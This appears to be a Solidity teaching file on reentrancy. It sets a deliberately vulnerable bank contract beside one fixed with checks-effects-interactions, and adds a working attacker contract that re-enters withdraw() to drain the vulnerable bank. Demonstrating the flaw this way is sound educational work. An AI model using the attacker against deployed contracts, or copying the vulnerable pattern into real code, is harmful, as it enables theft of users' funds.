// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice VULNERABLE: pays out before clearing the balance.
contract VulnerableBank is IBank {
    mapping(address account => uint256) public balanceOf;

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balanceOf[msg.sender];
        (bool ok,) = msg.sender.call{value: amount}(""); // control leaves the contract here
        require(ok, "transfer failed");
        balanceOf[msg.sender] = 0; // too late
    }
}

/// @notice Fixed with checks-effects-interactions.
contract SafeBank is IBank {
    mapping(address account => uint256) public balanceOf;

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balanceOf[msg.sender];
        balanceOf[msg.sender] = 0;
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");
    }
}

/// @notice Re-enters withdraw() from its receive hook until the bank is drained.
contract ReentrancyAttacker {
    IBank public immutable bank;
    uint256 public reentries;

    constructor(IBank bank_) {
        bank = bank_;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value && msg.value > 0) {
            reentries++;
            bank.withdraw();
        }
    }
}
